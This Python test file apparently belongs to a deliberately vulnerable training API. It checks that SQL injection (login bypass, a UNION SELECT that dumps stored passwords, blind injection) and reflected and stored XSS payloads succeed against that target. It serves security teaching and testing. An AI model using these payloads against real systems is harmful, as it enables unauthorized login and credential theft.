"""
A03:2021 Injection — SQL injection and reflected XSS.

Every test here asserts that the exploit WORKS against the deliberately
vulnerable API. A failure means the vulnerability can no longer be detected
(the payload, the detection logic, or the target changed).
"""
import pytest

from conftest import ADMIN, USER1, USER2

pytestmark = pytest.mark.vulnerable


class TestSQLInjectionLogin:
    """POST /api/login builds its query by string concatenation."""

    def test_comment_out_password_check_logs_in_as_admin(self, api):
        r = api.post("/api/login", json={"username": "admin' --", "password": "anything"})
        assert r.status_code == 200
        assert r.json()["user"]["role"] == "admin"

    @pytest.mark.parametrize("payload", [
        "' OR '1'='1",
        "' OR 1=1 --",
        "x' OR 'a'='a",
    ])
    def test_tautology_in_password_bypasses_authentication(self, api, payload):
        r = api.post("/api/login", json={"username": "admin", "password": payload})
        assert r.status_code == 200, f"payload {payload!r} did not bypass login"
        assert "token" in r.json()

    def test_wrong_password_without_injection_is_rejected(self, api):
        """Baseline: proves the bypass above comes from the payload, not from a broken login."""
        r = api.post("/api/login", json={"username": "admin", "password": "wrong"})
        assert r.status_code == 401


class TestSQLInjectionSearch:
    """GET /api/products/search?name= is interpolated into a LIKE clause."""

    def test_union_select_dumps_credentials_table(self, api):
        payload = "zzz%' UNION SELECT id, username, password, role FROM users --"
        r = api.get("/api/products/search", params={"name": payload})
        assert r.status_code == 200
        leaked = {(row["name"], row["price"]) for row in r.json()}
        assert (ADMIN["username"], ADMIN["password"]) in leaked
        assert (USER2["username"], USER2["password"]) in leaked

    def test_boolean_based_blind_injection_changes_result_set(self, api):
        true_rows = api.get("/api/products/search", params={"name": "%' AND 1=1 --"}).json()
        false_rows = api.get("/api/products/search", params={"name": "%' AND 1=2 --"}).json()
        assert len(true_rows) == 3
        assert false_rows == []

    def test_unbalanced_quote_leaks_database_error(self, api):
        r = api.get("/api/products/search", params={"name": "'"})
        assert r.status_code == 500
        assert "SQLITE_ERROR" in r.json()["error"]


class TestReflectedXSS:
    """GET /api/search?q= echoes the query into an HTML page without encoding."""

    @pytest.mark.parametrize("payload", [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "'\"><script>alert(1)</script>",
    ])
    def test_payload_is_reflected_unencoded_in_html(self, api, payload):
        r = api.get("/api/search", params={"q": payload})
        assert r.status_code == 200
        assert r.headers["Content-Type"].startswith("text/html")
        assert payload in r.text

    def test_no_content_security_policy_to_mitigate(self, api):
        r = api.get("/api/search", params={"q": "x"})
        assert "Content-Security-Policy" not in r.headers


class TestStoredXSS:
    def test_script_in_username_is_stored_and_served_back_verbatim(self, api):
        payload = "<script>alert('stored')</script>"
        user_id, _, _ = api.register(username=payload)
        r = api.get(f"/api/users/{user_id}")
        assert r.json()["username"] == payload
